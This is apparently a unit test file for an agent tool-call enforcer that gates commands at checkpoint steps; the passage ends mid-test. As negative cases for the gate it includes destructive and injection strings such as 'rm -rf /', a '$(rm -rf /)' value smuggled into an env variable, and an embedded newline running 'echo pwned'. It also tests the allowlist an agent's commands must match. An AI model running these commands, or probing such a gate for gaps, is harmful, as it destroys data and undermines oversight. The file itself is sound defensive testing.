/**
 * sequence-enforcer.test.ts — unit tests for the print-mode gate deadlock +
 * stale-pop state loss fix (#201).
 *
 * Covers: resolveMode print-aware default matrix, timeout park-vs-pop,
 * audit context (allowed+hint on blocked, warn_blocked would-block-only),
 * and verifier-gate advancement still working under warn mode.
 *
 * Pattern: exported internals + NODE_ENV=test seams (mirrors
 * repo-freshness.test.ts / review-enforcer/index.test.ts).
 * Run: npx tsx extensions/sequence-enforcer/sequence-enforcer.test.ts
 */
// #1868 SAFETY (incident comment 7736778864): MUST be the FIRST import — it
// installs a disposable HOME/XDG/PI_CODING_AGENT_DIR and sanitizes PATH/env
// BEFORE any import that captures home at load (review-enforcer
// NEUTRAL_GH_SHIM_DIR, sequence-enforcer BRIDGE_DIR). Never run against the
// real account HOME.
import { DISPOSABLE_PATHS, assertDisposableHome } from "../shared/test-disposable-home.js";
process.env.NODE_ENV = "test";

import {
  resolveMode,
  getExpectedToolsForStep,
  gateGuidance,
  isCheckpointEscape,
  rebaseInProgress,
  _setRebaseProbeForTest,
  _setRemotesProbeForTest,
  configuredRemotes,
  isConfiguredFetchSource,
  rebaseFetchTarget,
  rebaseTargetToken,
  isAllowedRebaseTarget,
  CHECKER_BASE_REF,
  rebaseAddTargets,
  checkpointWriteTargetAllowed,
  conflictedPaths,
  _setConflictedProbeForTest,
  validateToolCall,
  handleSequenceTimeout,
  parkDiagnosis,
  parkSuppressedByInFlight,
  SEQUENCE_PARK_CAP,
  SEQUENCE_INFLIGHT_MAX_MS,
  _exitRequestsForTest,
  _inFlightForTest,
  checkpointTokenOk,
  parseTokenTs,
  sanitizeRemoteUrl,
  scopedTokenFilePath,
  loadSteps,
  CHECKPOINT_WHITESPACE_REJECT,
  _setTokenFileForTest,
  _setForceFileForTest,
  _setRepoForTest,
  _setAuditSinkForTest,
  _setAuditSessionIdForTest,
  _auditSessionIdForTest,
  _setBridgeDirForTest,
  _pushSkillForTest,
  _stackForTest,
  _resetStateForTest,
  _markerCountForTest,
  readEnforcementLog,
  enforcementLogFile,
  type EnforcementLogEntry,
  default as sequenceEnforcer,
  type Step,
} from "./index.js";
import { isEnforcementBypassed } from "../shared/kill-switch.js";
import { recordCommandProvenance, readCommandProvenance } from "../shared/command-provenance.js";
import reviewEnforcer, { NEUTRAL_GH_SHIM_DIR, materializeGhShim } from "../review-enforcer/index.js";
import { ok, equal, deepEqual } from "node:assert/strict";
import { mkdtempSync, rmSync, writeFileSync, mkdirSync, readFileSync, existsSync, chmodSync, symlinkSync, realpathSync } from "node:fs";
import { tmpdir, homedir } from "node:os";
import { join, resolve } from "node:path";
import { pathToFileURL } from "node:url";
import { execSync, execFileSync } from "node:child_process";

// #383 (Task 3): the repo root the suite runs from — used for the escape-matrix
// absolute-path positives and the AGENT_INFRA_PATH guidance fixtures (resolved
// at module load, before any test chdirs).
const REPO_ROOT = resolve(".");

let passed = 0, failed = 0;
async function test(name: string, fn: () => void | Promise<void>) {
  try { await fn(); passed++; console.log(`  ✅ ${name}`); }
  catch (err: any) { failed++; console.log(`  ❌ ${name}: ${err.message}`); }
}
function section(name: string) { console.log(`\n${name}:`); }

// ── fixtures ─────────────────────────────────────────
const TMP_DIRS: string[] = [];
function tmpDir(name: string): string {
  const d = mkdtempSync(join(tmpdir(), `seq-${name}-`));
  TMP_DIRS.push(d);
  return d;
}

function makeStep(overrides: Partial<Step> = {}): Step {
  return {
    name: "step",
    type: "skill",
    skill: "",
    requires: [],
    produces: [],
    gate: "auto",
    retry: 1,
    timeout_seconds: 0,
    token_phase: "",
    ...overrides,
  };
}

function verifierSkillSteps(): Step[] {
  return [
    makeStep({ name: "scope", gate: "auto" }),
    makeStep({ name: "review", gate: "verifier" }),
    makeStep({ name: "implement", gate: "auto" }),
  ];
}

// captured console.log
let logs: string[] = [];
const origLog = console.log;
function captureStart() { logs = []; console.log = (line: string) => { logs.push(String(line)); }; }
function captureStop() { console.log = origLog; }

// captured console.warn — the session_start argv-warn note is a console.warn
// (distinct from the captureStart console.log sink above).
let warns: string[] = [];
const origWarn = console.warn;
function warnCaptureStart() { warns = []; console.warn = (line: string) => { warns.push(String(line)); }; }
function warnCaptureStop() { console.warn = origWarn; }

// audit sink capture — intercepts auditLog writes (test seam)
let auditEntries: Record<string, unknown>[] = [];
function auditCapture() { auditEntries = []; _setAuditSinkForTest((e) => auditEntries.push(e)); }
function auditRelease() { _setAuditSinkForTest(null); }

// fake timer capture — resetSequenceTimeout schedules a real
// setTimeout(…, 10min) which would hold the process open; stub it and fire
// the captured callback to exercise the timeout path (mirrors
// repo-freshness.test.ts setInterval stubbing).
const origSetTimeout = globalThis.setTimeout;
const origClearTimeout = globalThis.clearTimeout;
let timerCbs: Array<() => void> = [];
let clearedTimers: unknown[] = [];
function installFakeTimers() {
  timerCbs = [];
  clearedTimers = [];
  (globalThis as any).setTimeout = (cb: () => void) => { timerCbs.push(cb); return timerCbs.length; };
  (globalThis as any).clearTimeout = (id: unknown) => { clearedTimers.push(id); };
}
function restoreTimers() {
  (globalThis as any).setTimeout = origSetTimeout;
  (globalThis as any).clearTimeout = origClearTimeout;
}

// env set/restore helper — undefined value deletes the key
async function withEnv(kv: Record<string, string | undefined>, fn: () => void | Promise<void>) {
  const saved: Record<string, string | undefined> = {};
  for (const [k, v] of Object.entries(kv)) {
    saved[k] = process.env[k];
    if (v === undefined) delete process.env[k];
    else process.env[k] = v;
  }
  try { await fn(); }
  finally {
    for (const [k, v] of Object.entries(saved)) {
      if (v === undefined) delete process.env[k];
      else process.env[k] = v;
    }
  }
}

// argv save/restore helper — the session_start argv-warn note and resolveMode()
// run with DEFAULT args (real process.argv), so the bare-shell `pi -p`
// scenario is simulated by mutating process.argv for the duration of fn.
async function withArgv(argv: string[], fn: () => void | Promise<void>) {
  const saved = process.argv;
  process.argv = argv;
  try { await fn(); }
  finally { process.argv = saved; }
}

// ── #1868 SAFETY: disposable-home isolation guard + sentinel + subprocess ──
section("#1868 test isolation: disposable HOME before home-capturing imports");

await test("#1868 isolation guard: synthetic HOME/XDG/PI_CODING_AGENT_DIR and exact synthetic NEUTRAL_GH_SHIM_DIR", () => {
  assertDisposableHome("sequence-enforcer.test.ts");
  equal(process.env.HOME, DISPOSABLE_PATHS.home, "HOME is the disposable outer path");
  equal(process.env.PI_CODING_AGENT_DIR, DISPOSABLE_PATHS.agentDir, "PI_CODING_AGENT_DIR is the disposable inner path");
  equal(NEUTRAL_GH_SHIM_DIR, DISPOSABLE_PATHS.neutralShimDir,
    "review-enforcer captured its neutral shim dir from the disposable HOME (import-order guard)");
  ok(NEUTRAL_GH_SHIM_DIR.startsWith(DISPOSABLE_PATHS.root), "neutral shim dir is under the disposable root");
  equal(homedir(), DISPOSABLE_PATHS.home, "os.homedir() is the disposable HOME");
});

await test("#1868 isolation sentinel: executable synthetic shim materializes only inside the disposable root", () => {
  const p = assertDisposableHome("sentinel");
  const src = join(p.root, "sentinel-shim-src");
  mkdirSync(src, { recursive: true });
  const sentinel = join(src, "gh");
  writeFileSync(sentinel, "#!/usr/bin/env bash\necho SENTINEL-1868-OK\n", { mode: 0o755 });
  chmodSync(sentinel, 0o755);
  const neutral = materializeGhShim(src);
  equal(neutral, p.neutralShimDir, "materialized at the synthetic neutral dir");
  equal(realpathSync(join(p.neutralShimDir, "gh")), realpathSync(sentinel), "link points at the synthetic sentinel");
  const out = execFileSync(join(p.neutralShimDir, "gh"), { encoding: "utf-8" });
  ok(out.includes("SENTINEL-1868-OK"), "the synthetic sentinel is executable and runs from the disposable shim dir");
  ok(p.neutralShimDir.startsWith(p.root), "materialization stayed under the disposable root");
});

await test("#1868 isolation subprocess: child inherits synthetic env and resolves no live shim path", () => {
  const p = assertDisposableHome("subprocess");
  const isoUrl = pathToFileURL(join(REPO_ROOT, "extensions/shared/test-disposable-home.ts")).href;
  const revUrl = pathToFileURL(join(REPO_ROOT, "extensions/review-enforcer/index.ts")).href;
  const code = `
    (async () => {
      const iso = await import(${JSON.stringify(isoUrl)});
      iso.assertDisposableHome("child");
      const rev = await import(${JSON.stringify(revUrl)});
      console.log(JSON.stringify({
        home: process.env.HOME, agent: process.env.PI_CODING_AGENT_DIR, xdg: process.env.XDG_CONFIG_HOME,
        tmp: process.env.TMPDIR, path: process.env.PATH, neutral: rev.NEUTRAL_GH_SHIM_DIR,
        expected: iso.DISPOSABLE_PATHS.neutralShimDir, root: iso.DISPOSABLE_PATHS.root,
      }));
    })().catch((e) => { console.error(e); process.exit(1); });
  `;
  const raw = execFileSync(process.execPath, [...process.execArgv, "-e", code], {
    encoding: "utf-8", timeout: 60_000, env: process.env,
  });
  const child = JSON.parse(raw.trim().split("\n").pop()!);
  equal(child.home, p.home, "child HOME is synthetic");
  equal(child.agent, p.agentDir, "child PI_CODING_AGENT_DIR is synthetic");
  equal(child.xdg, join(p.home, ".config"), "child XDG_CONFIG_HOME is synthetic");
  equal(child.tmp, join(p.root, "tmp"), "child TMPDIR is synthetic");
  equal(child.neutral, p.neutralShimDir, "child resolves NEUTRAL_GH_SHIM_DIR from the synthetic HOME");
  equal(child.neutral, child.expected, "child neutral dir matches the disposable path");
  ok(String(child.root).startsWith(p.root), "child shares the disposable root");
  for (const seg of String(child.path).split(":")) {
    ok(!/\/\.pi\/agent\/shims(\/|$)/.test(seg) && !/\/gh-(limit|rest)(\/|$)/.test(seg),
      `child PATH carries no live shim entry (got ${seg})`);
  }
});

// mode-file harness (#380 review P3): session_start reads the REAL MODE_FILE
// (/tmp/agent-sequence-mode) with default resolveMode() args — there is no
// test seam for it (deliberate: the file is the documented Change-Mode
// mechanism, not a test hook). The harness saves the file's current content,
// writes/deletes the scenario state, runs fn, then restores the original
// content (or removes the file if it was absent) in a finally. The mode file
// is routinely written by agents anyway; restore-in-finally keeps this safe.
const MODE_FILE_REAL = "/tmp/agent-sequence-mode";
async function withModeFile(content: string | null, fn: () => void | Promise<void>) {
  const had = existsSync(MODE_FILE_REAL);
  const saved = had ? readFileSync(MODE_FILE_REAL, "utf-8") : null;
  try {
    if (content === null) {
      try { rmSync(MODE_FILE_REAL); } catch { /* already absent */ }
    } else {
      writeFileSync(MODE_FILE_REAL, content, "utf-8");
    }
    await fn();
  } finally {
    try {
      if (had) writeFileSync(MODE_FILE_REAL, saved!, "utf-8");
      else { try { rmSync(MODE_FILE_REAL); } catch { /* already absent */ } }
    } catch { /* best-effort restore */ }
  }
}

// fake pi harness — multi-handler dispatch (Task 6 Step 0, pulled forward for
// #357 Task 3's F2 activation tests): pi delivers tool_call events to ALL
// registered handlers in registration order (read-tracker first, then
// enforcement). Previously only the last handler per event ran, making the
// read-handler/enforcement interplay untestable.
type Handler = (ev?: any, ctx?: any) => Promise<unknown>;
function fakePi(): { pi: any; handlers: Record<string, Handler> } {
  const registered: Record<string, Handler[]> = {};
  return {
    pi: {
      on: (ev: string, h: Handler) => { (registered[ev] ??= []).push(h); },
    },
    handlers: new Proxy({} as Record<string, Handler>, {
      // #357 review (Bug-scan P2): await each handler IN ORDER and return the
      // last settled result — pi's emitToolCall awaits handlers sequentially;
      // the previous fire-and-collect silently diverged the moment any handler
      // became genuinely async (enforcement must see the read-tracker's push).
      get: (_t, prop: string) => async (ev?: any, ctx?: any) => {
        let result: unknown;
        for (const h of registered[prop] ?? []) result = await h(ev, ctx);
        return result;
      },
    }),
  };
}

async function main() {

installFakeTimers();
_setBridgeDirForTest(tmpDir("bridge"));

// ── checkpointTokenOk — token acceptance matrix (#357 Task 2) ──
section("checkpointTokenOk — token acceptance matrix");

// #383 (Task 3): the token payload now carries a repo field by default (the
// checker's URL-form contract — `_apply_token` writes mode + repo); T-tests
// override it via ...extra and bind the enforcer side via
// _setRepoForTest(TEST_REPO) in the affected sections.
const TEST_REPO = "https://github.com/org/repo.git";
const OTHER_REPO = "https://github.com/other/repo.git";
function writeTokenPath(ts: unknown, extra: Record<string, unknown> = {}): string {
  const d = tmpDir("tok");
  const p = join(d, "token.json");
  writeFileSync(p, JSON.stringify({ verdict: "CLEAR", phase: "implement", ts, repo: TEST_REPO, ...extra }));
  _setTokenFileForTest(p);
  return p;
}
function writeToken(ts: unknown, extra: Record<string, unknown> = {}): void {
  writeTokenPath(ts, extra);
}

await test("parseTokenTs: ISO string → epoch ms", () => {
  const ms = parseTokenTs("2026-08-28T22:29:16.164Z");
  ok(typeof ms === "number" && Number.isFinite(ms), "ISO parsed to finite ms");
});

await test("parseTokenTs: numeric-ms number → as-is", () => {
  // ⛔ ONE `Date.now()`, NOT TWO (measured RED on CI, run 42732698043). `equal(parseTokenTs(Date.now()),
  // Date.now())` compares two DIFFERENT reads of the clock, so it fails by 1 ms whenever the tick lands
  // between them — a flaky RED on a required check, which is a false block on every PR that touches a
  // different file. The subject is "a numeric-ms value passes through unchanged", and that is what this
  // asserts now.
  const now = Date.now();
  equal(parseTokenTs(now), now);
});

await test("parseTokenTs: numeric-s (1.7e9) → ×1000 → ms", () => {
  const s = Math.floor(Date.now() / 1000);
  equal(parseTokenTs(s), s * 1000);
});

await test("parseTokenTs: garbage / null / undefined → null (fail-closed)", () => {
  equal(parseTokenTs("garbage"), null);
  equal(parseTokenTs(""), null);
  equal(parseTokenTs(null), null);
  equal(parseTokenTs(undefined), null);
  equal(parseTokenTs({}), null);
});

await test("ISO fresh CLEAR token → ok (the writer's actual contract)", () => {
  try {
    writeToken(new Date().toISOString());
    const r = checkpointTokenOk(makeStep({ name: "check", gate: "checkpoint", token_phase: "implement" }));
    ok(r.ok, r.reason);
  } finally { _setTokenFileForTest(null); }
});

await test("numeric epoch-ms fresh → ok", () => {
  try {
    writeToken(Date.now());
    ok(checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "implement" })).ok);
  } finally { _setTokenFileForTest(null); }
});

await test("numeric epoch-s fresh → ok (<1e12 → ×1000)", () => {
  try {
    writeToken(Math.floor(Date.now() / 1000));
    ok(checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "implement" })).ok);
  } finally { _setTokenFileForTest(null); }
});

await test("stale (>10 min) → block", () => {
  try {
    writeToken(new Date(Date.now() - 11 * 60 * 1000).toISOString());
    ok(!checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "implement" })).ok, "stale must block");
  } finally { _setTokenFileForTest(null); }
});

await test("TTL boundary: now−599s → ok; now−601s → block", () => {
  try {
    writeToken(new Date(Date.now() - 599_000).toISOString());
    ok(checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "implement" })).ok, "599s inside TTL");
    _setTokenFileForTest(null);
    writeToken(new Date(Date.now() - 601_000).toISOString());
    ok(!checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "implement" })).ok, "601s outside TTL");
  } finally { _setTokenFileForTest(null); }
});

// #383 (Task 3) T16: this was "future-ts skew (now+300s) → ok until the skew
// passes (pinned)" — REVERSED with the tamper rationale: a future-ts token
// never TTL-expires, and in no-board mode where all phases CLEAR, ONE tampered
// token would satisfy every gate in a session. Symmetric with the force-file
// future-ts rejection (index.ts:767).
await test("future-ts real-token (now+300s) → named-reason BLOCK (T16 tamper rationale)", () => {
  try {
    writeToken(new Date(Date.now() + 300_000).toISOString());
    const r = checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "implement" }));
    ok(!r.ok, "future ts = named-reason BLOCK (was ok-until-skew-passes)");
    ok(r.reason.includes("future"), "reason names the future-ts rejection");
  } finally { _setTokenFileForTest(null); }
});

await test("wrong verdict → block", () => {
  try {
    writeToken(new Date().toISOString(), { verdict: "UNKNOWN" });
    ok(!checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "implement" })).ok);
  } finally { _setTokenFileForTest(null); }
});

await test("corrupt JSON → block", () => {
  try {
    const d = tmpDir("tokcorrupt");
    writeFileSync(join(d, "token.json"), "not json{{{}}");
    _setTokenFileForTest(join(d, "token.json"));
    ok(!checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "implement" })).ok);
  } finally { _setTokenFileForTest(null); }
});

await test("NaN ts → block (the root-cause NaN path — Number(ISO) === NaN)", () => {
  try {
    writeToken("garbage-not-a-date");
    ok(!checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "implement" })).ok);
  } finally { _setTokenFileForTest(null); }
});

// ── #357 Task 3: token_phase + env path + fail-closed + loadSteps paths + F2 ──
section("checkpointTokenOk — token_phase, env path, fail-closed");

await test("phase-match token → ok", () => {
  try {
    writeToken(new Date().toISOString(), { phase: "implement" });
    ok(checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "implement" })).ok);
  } finally { _setTokenFileForTest(null); }
});

await test("phase-mismatch token → block", () => {
  try {
    writeToken(new Date().toISOString(), { phase: "scope" });
    const r = checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "implement" }));
    ok(!r.ok, "wrong-phase must block");
    ok(r.reason.includes("≠ required"), "reason names the phase mismatch");
  } finally { _setTokenFileForTest(null); }
});

await test("missing token_phase on a checkpoint step → fail-closed block (clear message)", () => {
  try {
    // even with a perfectly valid token in place, the gate is unpassable-by-design
    writeToken(new Date().toISOString(), { phase: "implement" });
    const r = checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "" }));
    ok(!r.ok, "missing token_phase blocks");
    ok(r.reason.includes("token_phase"), "reason names the missing declaration");
  } finally { _setTokenFileForTest(null); }
});

await test("PARALLEL_CHECK_TOKEN_FILE (PLAIN env name — writer's contract) honored", async () => {
  const d = tmpDir("tokenenv");
  const p = join(d, "token.json");
  writeFileSync(p, JSON.stringify({ verdict: "CLEAR", phase: "implement", ts: new Date().toISOString() }));
  await withEnv({ PARALLEL_CHECK_TOKEN_FILE: p }, () => {
    _setTokenFileForTest(null);
    try {
      ok(checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "implement" })).ok,
        "env-path token must be honored");
    } finally { _setTokenFileForTest(null); }
  });
});

// ── loadSteps — token_phase through BOTH extraction paths (#357 Task 3) ──
section("loadSteps — token_phase extraction paths");

function fixtureSkill(dir: string): string {
  const p = join(dir, "SKILL.md");
  writeFileSync(p, `---\nname: fixture\nsteps:\n  - name: plan\n    type: skill\n    gate: auto\n  - name: check\n    type: skill\n    gate: checkpoint\n    token_phase: implement\n  - name: implement\n    type: skill\n    gate: auto\n---\n\n# Fixture\n`);
  return p;
}

await test("frontmatter path: token_phase survives loadSteps (the _try_frontmatter parse)", () => {
  _resetStateForTest();
  const d = tmpDir("fm");
  const skillPath = fixtureSkill(d);
  const steps = loadSteps(skillPath);
  ok(steps && steps.length === 3, "3 steps parsed");
  const check = steps!.find((s) => s.name === "check");
  ok(check && check.gate === "checkpoint", "checkpoint gate parsed");
  ok(check && check.token_phase === "implement", "token_phase survives frontmatter path");
});

await test("module path: normalization restores token_phase when the module drops it (eldato bridge)", () => {
  _resetStateForTest();
  const d = tmpDir("mod");
  const toolsDir = join(d, "tools");
  mkdirSync(toolsDir, { recursive: true });
  // eldato's skill_declaration.py does NOT emit token_phase (the dead-code root
  // cause) — the bridge normalization must re-read frontmatter and restore it.
  writeFileSync(join(toolsDir, "skill_declaration.py"), `
def extract_steps_from_skill(path):
    class Step:
        def __init__(self, name, gate):
            self.name = name; self.type = 'skill'; self.skill = ''
            self.requires = []; self.produces = []
            self.gate = gate
            self.retry = 1; self.timeout_seconds = 0
    return [Step('plan', 'auto'), Step('check', 'checkpoint'), Step('implement', 'auto')]
`);
  const skillPath = fixtureSkill(d);
  const saved = process.env.AGENT_TOOLS_PATH;
  process.env.AGENT_TOOLS_PATH = toolsDir;
  try {
    const steps = loadSteps(skillPath);
    ok(steps && steps.length === 3, "3 steps from module path");
    const check = steps!.find((s) => s.name === "check");
    ok(check && check.gate === "checkpoint", "checkpoint gate from module");
    ok(check && check.token_phase === "implement", "token_phase RESTORED by normalization (module dropped it)");
  } finally {
    if (saved === undefined) delete process.env.AGENT_TOOLS_PATH;
    else process.env.AGENT_TOOLS_PATH = saved;
  }
});

// #357 Task 3 F2: the read handler only activates the pipeline in a WORKTREE
// (the inWorktree check runs git rev-parse from cwd). Build a real throwaway
// git worktree fixture (mirrors auto-sync.test.ts temp-repo pattern) so the
// activation path actually fires in tests.
function makeWorktreeSkill(dir: string, content: string): { wt: string } {
  const common = join(dir, "bare.git");
  execSync(`git init --bare -q -b main "${common}"`);
  const seed = join(dir, "seed");
  execSync(`git clone -q "${common}" "${seed}"`);
  execSync(`git -C "${seed}" config user.email f2@test.local`);
  execSync(`git -C "${seed}" config user.name f2test`);
  writeFileSync(join(seed, "f.txt"), "x\n");
  execSync(`git -C "${seed}" add -A`);
  execSync(`git -C "${seed}" commit -q -m seed`);
  execSync(`git -C "${seed}" push -q origin main`);
  const wt = join(dir, "wt");
  execSync(`git -C "${seed}" worktree add -q "${wt}"`);
  writeFileSync(join(wt, "SKILL.md"), content);
  return { wt };
}

// ── F2: fail-closed warning at activation (#357 Task 3) ──
section("F2 — fail-closed warning at skill activation");

await test("checkpoint step missing token_phase → warning fires at activation", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  const d = tmpDir("f2bad");
  const { wt } = makeWorktreeSkill(d, `---\nname: badfixture\nsteps:\n  - name: check\n    type: skill\n    gate: checkpoint\n---\n`);
  const savedCwd = process.cwd();
  await withEnv(
    { PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
    async () => {
      sequenceEnforcer(pi as any);
      captureStart();
      try {
        process.chdir(wt);
        await handlers.tool_call!({ toolName: "read", input: { path: join(wt, "SKILL.md") } });
      } finally {
        process.chdir(savedCwd);
        captureStop();
      }
      ok(logs.some((l) => l.includes("⚠️ F2:") && l.includes("check")), "F2 warning lists the step");
    },
  );
});

await test("checkpoint step WITH token_phase → no F2 warning", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  const d = tmpDir("f2good");
  const { wt } = makeWorktreeSkill(d, `---\nname: goodfixture\nsteps:\n  - name: plan\n    type: skill\n    gate: auto\n  - name: check\n    type: skill\n    gate: checkpoint\n    token_phase: implement\n---\n`);
  const savedCwd = process.cwd();
  await withEnv(
    { PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
    async () => {
      sequenceEnforcer(pi as any);
      captureStart();
      try {
        process.chdir(wt);
        await handlers.tool_call!({ toolName: "read", input: { path: join(wt, "SKILL.md") } });
      } finally {
        process.chdir(savedCwd);
        captureStop();
      }
      ok(logs.some((l) => l.includes("📖 Activated")), "skill actually activated (real negative test)");
      ok(!logs.some((l) => l.includes("⚠️ F2:")), "no F2 warning for a well-declared skill");
    },
  );
});

await test("checkpoint step WITH token_phase in path containing F2 → no F2 warning (#4767)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  const d = tmpDir("F2-in-path");
  const { wt } = makeWorktreeSkill(d, `---\nname: goodfixture\nsteps:\n  - name: plan\n    type: skill\n    gate: auto\n  - name: check\n    type: skill\n    gate: checkpoint\n    token_phase: implement\n---\n`);
  const savedCwd = process.cwd();
  await withEnv(
    { PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
    async () => {
      sequenceEnforcer(pi as any);
      captureStart();
      try {
        process.chdir(wt);
        await handlers.tool_call!({ toolName: "read", input: { path: join(wt, "SKILL.md") } });
      } finally {
        process.chdir(savedCwd);
        captureStop();
      }
      ok(logs.some((l) => l.includes("📖 Activated") && l.includes("F2")), "activated log path contains F2 (non-vacuous)");
      ok(!logs.some((l) => l.includes("⚠️ F2:")), "path containing F2 does not false-trigger F2 warning check");
    },
  );
});

// ── auditLog — NODE_ENV=test sink hygiene (#357 Task 8, landed early) ──
section("auditLog — no production writes under NODE_ENV=test without a sink");

await test("auditLog with no sink under NODE_ENV=test → ZERO production writes (probe-hygiene)", async () => {
  const auditPath = join(homedir(), ".pi", "agent", "audit", "enforcement.jsonl");
  const before = existsSync(auditPath) ? readFileSync(auditPath, "utf-8") : "";
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  _setAuditSinkForTest(null); // NO sink — without the NODE_ENV=test guard this WOULD write the production log
  try {
    await withEnv(
      { PI_MODE: "print", AGENT_SEQUENCE_MODE: "gate", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        // a real handler path: blocked call at a pending checkpoint — auditLog
        // (event: blocked) fires; it must NOT reach the production file.
        _pushSkillForTest("/repo/skills/check/SKILL.md", [makeStep({ name: "check", gate: "checkpoint", token_phase: "plan" })], 0);
        await handlers.tool_call!({ toolName: "bash", toolCallId: "hyg1", input: { command: "rm -rf /" } });
        // and a warn-mode checkpoint_skipped_warn path
        await withEnv(
          { PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
          async () => {
            await handlers.tool_call!({ toolName: "bash", toolCallId: "hyg2", input: { command: "rm -rf /" } });
          },
        );
      },
    );
  } finally {
    _setAuditSinkForTest(null);
  }
  const after = existsSync(auditPath) ? readFileSync(auditPath, "utf-8") : "";
  equal(after, before, "no entries appended to the production audit log");
});

// ── #357 Task 6: checkpoint escape-hatch matrix ───────
section("checkpoint escape-hatch (d) — matrix");

function checkpointStep() {
  return makeStep({ name: "check", gate: "checkpoint", token_phase: "plan" });
}

// pending checkpoint (no token file) → escape applies
await test("ALLOWED: parallel_work_check.sh plan (sole command)", () => {
  ok(!validateToolCall("bash", "parallel_work_check.sh plan", checkpointStep(), "gate").block);
});

await test("ALLOWED: python3 /path/parallel_work_check.py plan (.py suffix)", () => {
  ok(!validateToolCall("bash", "python3 /repo/operations/coordination/parallel_work_check.py plan", checkpointStep(), "gate").block);
});

await test("ALLOWED: env GH_TOKEN=x parallel_work_check.sh plan (positive allowlist)", () => {
  ok(!validateToolCall("bash", "env GH_TOKEN=abc123 parallel_work_check.sh plan", checkpointStep(), "gate").block);
});

await test("ALLOWED: uv run parallel_work_check.sh plan", () => {
  ok(!validateToolCall("bash", "uv run parallel_work_check.sh plan", checkpointStep(), "gate").block);
});

// #383 (Task 3) escape-matrix positives — the two guidance-print forms MUST
// pass the escape regex (Task 4's skills rewrite tells agents to run exactly
// these forms; a false reject would make the printed guidance unexecutable at
// the gate). The env allowlist is GH_TOKEN|CHECKOUT_GUARD_ENFORCE|AGENT_INFRA_PATH
// — PARALLEL_CHECK_BIN is deliberately NOT in it.
await test("ALLOWED (escape-matrix positive): env CHECKOUT_GUARD_ENFORCE=1 <abs>/scripts/parallel_work_check.sh start", () => {
  const step = makeStep({ name: "check", gate: "checkpoint", token_phase: "start" });
  ok(!validateToolCall("bash", `env CHECKOUT_GUARD_ENFORCE=1 ${REPO_ROOT}/scripts/parallel_work_check.sh start`, step, "gate").block);
});

await test("ALLOWED (escape-matrix positive): env AGENT_INFRA_PATH=<abs> <abs>/scripts/parallel_work_check.sh plan", () => {
  ok(!validateToolCall("bash", `env AGENT_INFRA_PATH=${REPO_ROOT} ${REPO_ROOT}/scripts/parallel_work_check.sh plan`, checkpointStep(), "gate").block);
});

await test("ALLOWED: read + loop_enforcer (the #7470 escape, never blocked)", () => {
  ok(!validateToolCall("read", "", checkpointStep(), "gate").block);
  ok(!validateToolCall("loop_enforcer", "", checkpointStep(), "gate").block);
});

await test("BLOCKED: bare name (no phase arg)", () => {
  ok(validateToolCall("bash", "parallel_work_check.sh", checkpointStep(), "gate").block);
});

await test("BLOCKED: rm -rf / (unrelated destructive command)", () => {
  ok(validateToolCall("bash", "rm -rf /", checkpointStep(), "gate").block);
});

await test("BLOCKED: git commit && parallel_work_check.sh plan (chain)", () => {
  ok(validateToolCall("bash", "git commit -m x && parallel_work_check.sh plan", checkpointStep(), "gate").block);
});

await test("BLOCKED: parallel_work_check.sh plan & (background)", () => {
  ok(validateToolCall("bash", "parallel_work_check.sh plan &", checkpointStep(), "gate").block);
});

await test("BLOCKED: embedded newline", () => {
  ok(validateToolCall("bash", "parallel_work_check.sh plan\necho pwned", checkpointStep(), "gate").block);
});

await test("BLOCKED: tab whitespace", () => {
  ok(validateToolCall("bash", "parallel_work_check.sh\tplan", checkpointStep(), "gate").block);
});

await test("BLOCKED: NBSP (U+00A0) whitespace", () => {
  ok(validateToolCall("bash", "parallel_work_check.sh\u00a0plan", checkpointStep(), "gate").block);
});

await test("BLOCKED: Ogham space (U+1680) whitespace", () => {
  ok(validateToolCall("bash", "parallel_work_check.sh\u1680plan", checkpointStep(), "gate").block);
});

await test("BLOCKED: env value injection $(rm -rf /)", () => {
  ok(validateToolCall("bash", "env GH_TOKEN=$(rm -rf /) parallel_work_check.sh plan", checkpointStep(), "gate").block);
});

await test("BLOCKED: sudo env GH_TOKEN=x parallel_work_check.sh plan (env-before-sudo order)", () => {
  ok(validateToolCall("bash", "sudo env GH_TOKEN=x parallel_work_check.sh plan", checkpointStep(), "gate").block);
});

await test("BLOCKED: cd /tmp && parallel_work_check.sh plan", () => {
  ok(validateToolCall("bash", "cd /tmp && parallel_work_check.sh plan", checkpointStep(), "gate").block);
});

await test("BLOCKED: python3 -m parallel_work_check plan (module flag)", () => {
  ok(validateToolCall("bash", "python3 -m parallel_work_check plan", checkpointStep(), "gate").block);
});

await test("BLOCKED: /usr/bin/python3 absolute interpreter", () => {
  ok(validateToolCall("bash", "/usr/bin/python3 parallel_work_check.py plan", checkpointStep(), "gate").block);
});

await test("BLOCKED: task tool (not an escape tool)", () => {
  ok(validateToolCall("task", "", checkpointStep(), "gate").block);
});

await test("U+0020-not-rejected regression: the reject-set does NOT match a plain space", () => {
